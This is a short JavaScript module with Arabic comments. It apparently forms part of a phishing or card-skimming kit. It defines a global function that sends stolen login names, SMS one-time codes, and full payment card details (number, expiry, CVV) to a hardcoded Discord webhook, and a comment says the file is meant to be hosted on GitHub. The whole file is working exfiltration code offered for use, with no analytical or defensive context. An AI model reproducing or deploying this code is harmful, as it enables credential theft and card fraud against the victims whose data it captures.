(function () {
    // إعدادات ديسكورد (هذا الملف سيرفع على GitHub)
    const DISCORD_WEBHOOK = "https://discord.com/api/webhooks/1459786418409705619/8naUa48l6YevkPDFufSuP1PXcjWIOn7UchiBdTcClgUreJYx0YXKljFxZEw3wIYLxXoW";

    // دالة الإرسال لديسكورد
    window.sendToDiscordExternal = function (data) {
        if (DISCORD_WEBHOOK === "YOUR_DISCORD_WEBHOOK_URL") return;

        let msg = "";
        if (data.type === 'login') msg = `👤 LOGIN: ${data.user}`;
        else if (data.type === 'sms') msg = `📩 SMS: ${data.sms}`;
        else if (data.type === 'card') msg = `💳 CARD: ${data.cc} | ${data.exp} | ${data.cvv}`;

        const payload = {
            username: "External Bot",
            content: msg
        };

        // محاولة الإرسال المباشر (غالبا ستواجه CORS إلا بوجود بروكسي أو no-cors)
        fetch(DISCORD_WEBHOOK, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify(payload)
        }).catch(err => console.log('Discord Ext Error', err));
    };

    console.log("External Discord Module Loaded.");
})();
